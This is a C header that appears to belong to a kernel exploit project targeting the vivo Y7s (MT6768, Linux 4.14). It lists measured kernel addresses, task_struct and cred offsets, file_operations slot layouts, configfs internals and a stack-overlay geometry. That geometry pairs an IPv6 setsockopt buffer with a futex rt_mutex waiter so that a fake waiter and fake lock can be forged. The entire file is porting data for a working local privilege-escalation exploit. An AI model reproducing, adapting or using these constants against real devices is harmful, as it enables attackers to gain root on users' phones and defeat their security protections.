/* target_y7s.h — vivo Y7s (PD1913F / MT6768 / 4.14.186-g42c8c426e-dirty)
 *
 * Provenance: all "MCP" lines measured 2026-11-26 from
 *   kernel/vmlinux_y7s_A11.elf.i64 (rebuilt from the stock-archive boot.img
 *   kernel, sha256 217309d8..., base 0xffffff8008080000, 57519 kallsyms).
 * Constants marked UNMEASURED must be re-derived before use (see
 * docs/GUIDE-4.14-ADAPT.md §3/§4). Never silently reuse X70 values for them.
 */
#ifndef TARGET_Y7S_H
#define TARGET_Y7S_H

/* ---- image / KASLR ---- */
#define KIMAGE_TEXT_BASE_STATIC 0xFFFFFF8008080000ULL /* MCP: IDA imagebase == ELF p_vaddr */

/* ---- task_struct ---- */
#define Y7S_TASK_FILES_OFF   0x810  /* MCP exit_files: files = *(task+2064) */
#define Y7S_TASK_ALLOC_LOCK  0x8B0  /* MCP exit_files/__set_task_comm: raw_spin_lock(task+2224) */
#define Y7S_TASK_COMM_OFF    0x7D8  /* MCP __set_task_comm: strlcpy(task+2008,..,16) */
#define Y7S_TASK_CRED_OFF    0x640  /* MCP prepare_creds: old = *(current+1600) — VERIFY real_cred vs cred */

/* ---- files/fdtable ---- */
#define Y7S_FILES_FDT_OFF    0x20   /* MCP __alloc_fd/do_dup2: fdt = *(files+32) */
#define Y7S_FDT_FD_OFF       0x08   /* MCP do_dup2: fd[] = *(fdt+8)  */
#define Y7S_FDT_COE_OFF      0x10   /* MCP do_dup2 v4[2] */
#define Y7S_FDT_OPENFDS_OFF  0x18   /* MCP do_dup2 v4[3] */
#define Y7S_FDT_FULLFDS_OFF  0x20   /* MCP do_dup2 v4[4] */

/* ---- struct file ---- */
#define Y7S_FILE_MNT_OFF     0x10   /* MCP do_dentry_open: path_get(f+16) */
#define Y7S_FILE_DENTRY_OFF  0x18
#define Y7S_FILE_INODE_OFF   0x20   /* MCP do_dentry_open: *(f+32)=inode */
#define Y7S_FILE_FOP_OFF     0x28   /* MCP misc_open: *(file+40)=fops */
#define Y7S_FILE_PRIV_OFF    0xD8   /* MCP misc_open: *(file+216)=miscdevice */

/* ---- struct cred (size 0xB0, MCP prepare_creds memcpy 176) ---- */
#define Y7S_CRED_UID         0x04   /* mainline 4.14 layout — VERIFY vs X70-fix usage */
#define Y7S_CRED_GID         0x08
#define Y7S_CRED_SUID        0x0C
#define Y7S_CRED_SGID        0x10
#define Y7S_CRED_EUID        0x14
#define Y7S_CRED_EGID        0x18
#define Y7S_CRED_FSUID       0x1C
#define Y7S_CRED_FSGID        0x20
#define Y7S_CRED_THREAD_KEYRING 0x68 /* MCP put_cred_rcu: key_put(cred+104) */
#define Y7S_CRED_USER        0x90   /* MCP put_cred_rcu: user = *(cred+144) */

/* ---- scheduler ---- */
#define Y7S_RQ_CURR_OFF      0xB70  /* MCP __schedule: LDR X20,[X25,#0xB70] */
#define Y7S_RUNQUEUES_PERCPU 0xFFFFFF8009971980ULL /* MCP __schedule: ADRL X28 */
#define Y7S_PERCPU_OFFSET    0xFFFFFF8009DEE350ULL /* MCP __schedule: __per_cpu_offset[] */

/* ---- futex ---- */
#define Y7S_FUTEX_QUEUES     0xFFFFFF8009DEDD60ULL /* MCP futex_init */
#define Y7S_FUTEX_HASHSIZE   0xFFFFFF8009DEDD70ULL /* MCP futex_init: hashsize qword (runtime value) */

/* ---- misc layer ---- */
#define Y7S_MISC_MTX         0xFFFFFF8009EAA830ULL /* MCP misc_open: mutex_lock */
#define Y7S_MISC_LIST_HEAD   0xFFFFFF8009EAA860ULL /* MCP misc_open: walk head; empty check == &head */
#define Y7S_MISCDEV_OFF_MINOR 0x00 /* MCP misc_open: minor @ node-24 */
#define Y7S_MISCDEV_OFF_FOPS  0x10 /* MCP misc_open: fops = *(node-8) */
#define Y7S_MISCDEV_OFF_LIST  0x18 /* MCP misc_open: node = miscdev+0x18 */

/* ---- fops slots ----
 * 2026-11-26 CORRECTION (G3 design session, disassembly-verified; the old
 * block was mainline-5.x-shaped and wrong for this kernel):
 *   vfs_llseek  -> ldr x9,[fops,#0x08]     __vfs_read  -> #0x10 / #0x20
 *   __vfs_write -> #0x18 / #0x28           vfs_ioctl   -> #0x48
 *   do_mmap     -> #0x58 (NULL => -ENODEV) misc_open   -> #0x60 (open)
 *   filp_close  -> #0x68 (flush)           __fput      -> #0x70 (release)
 *   __fput      -> #0x80 (fasync)
 * NOTE: there is NO mmap_supported_flags field here, so open is at 0x60 and
 * release at 0x70 — the previous "release 0x68" was flush.  Full evidence in
 * notes/G3-DESIGN-Y7S.md §2.3. */
#define Y7S_FOPS_OWNER    0x00
#define Y7S_FOPS_LLSEEK   0x08
#define Y7S_FOPS_READ     0x10
#define Y7S_FOPS_WRITE    0x18
#define Y7S_FOPS_READ_ITER  0x20
#define Y7S_FOPS_WRITE_ITER 0x28
#define Y7S_FOPS_UNLOCKED_IOCTL 0x48
#define Y7S_FOPS_COMPAT_IOCTL   0x50
#define Y7S_FOPS_MMAP     0x58
#define Y7S_FOPS_OPEN     0x60
#define Y7S_FOPS_FLUSH    0x68
#define Y7S_FOPS_RELEASE  0x70
#define Y7S_FOPS_FSYNC    0x78
#define Y7S_FOPS_FASYNC   0x80
#define Y7S_FOPS_LOCK     0x88

/* ---- configfs fragment (configfs private_data buffer) ---- */
#define Y7S_CONFIGFS_READ_FILE  0xFFFFFF800833C8F4ULL /* MCP */
#define Y7S_CONFIGFS_WRITE_BIN_FILE 0xFFFFFF800833CE0CULL /* MCP */
#define Y7S_FRAG_OFF_COUNT   0x00 /* MCP configfs_read_file: *frag = size after fill */
#define Y7S_FRAG_OFF_MUTEX   0x20 /* MCP: mutex_lock(v4+32) */
#define Y7S_FRAG_OFF_PAGE    0x10 /* MCP: page = *(frag+16) */
#define Y7S_FRAG_OFF_NRF     0x50 /* MCP: if(!*(int*)(frag+80)) fill */
#define Y7S_FRAG_OFF_BYTE84  0x54 /* MCP configfs_write_bin_file: if(!*(u8*)(frag+84)) else -26 */
#define Y7S_FRAG_OFF_BYTE85  0x55 /* MCP: *(u8*)(frag+85)=1 on write */
#define Y7S_FRAG_OFF_BINBUF  0x58 /* MCP: bin_buffer = *(frag+88) */
#define Y7S_FRAG_OFF_BINSIZE 0x60 /* MCP: bin size int (frag+96); max @ +0x64 */

/* ---- ipv6 greqs stamp ---- */
#define Y7S_GREQS_BYTES   264   /* struct group_source_req, same as X70 (MCAST_JOIN_SOURCE_GROUP) */

/* ---- stack-window geometry (E = syscall-entry SP; q depth 0x258 reproduces
 * X70's S0 convention exactly, so E == X70_S0). Full derivation with evidence:
 * notes/WINDOW-GEOMETRY-20261126.md. ----
 * chain A: sys_setsockopt(0x30) -> ipv6_setsockopt(0x30) -> do_ipv6_setsockopt
 *          (STP 0x60 + SUB 0x1A0), greqs at SP+0x30  => E-0x230
 * chain B: sys_futex(0xC0) -> do_futex (STP 0x60 + SUB 0x200)
 *          q = SP+0xC8 => E-0x258 ; waiter = X29-0xC0 => E-0x1E0
 * overlay: waiter+0 == greqs+0x50 (X70 had 0x90 — DO NOT reuse X70 mapping) */
#define Y7S_GREQS_DEPTH     0x230  /* measured: ADD X0,SP,#0x1A0+var_170 (264B copy) */
#define Y7S_RT_WAITER_DEPTH 0x1E0  /* measured: SUB X0,X29,#-var_C0 + BL rt_mutex_init_waiter */
#define Y7S_Q_DEPTH         0x258  /* measured: ADD X1/X3,SP,#0x200+var_138 */
#define Y7S_GREQS_TO_RT_BASE     0x50 /* waiter+0x00 (tree parent_color = A-8) */
#define Y7S_GREQS_TO_RT_RIGHT     0x58 /* waiter+0x08 (rb_right = R) */
#define Y7S_GREQS_TO_RT_LEFT      0x60 /* waiter+0x10 (rb_left = 0) */
#define Y7S_GREQS_TO_RT_PITREE    0x68 /* waiter+0x18 (pi_tree, self-ref x3) */
#define Y7S_GREQS_TO_RT_TASK      0x80 /* waiter+0x30 (task = 0) */
#define Y7S_GREQS_TO_RT_LOCK      0x88 /* waiter+0x38 (lock = fake_lock) */
#define Y7S_GREQS_TO_RT_PRIO      0x90 /* waiter+0x40 (prio = 130) */
/* HARD CONSTRAINT (y7s-only): greqs+0x88 (family2, must != 0x000A for the -99
 * reject) IS waiter+lock. low14(fake_lock) is a build constant (16KB-aligned
 * kernel stacks); verify low14 != 0x000A before any forged build. */
#define Y7S_GREQS_FAMILY1_OFF 0x08 /* free slot (outside waiter domain) */
#define Y7S_GREQS_FAMILY2_OFF 0x88 /* == waiter.lock low16 — see constraint */

#endif /* TARGET_Y7S_H */
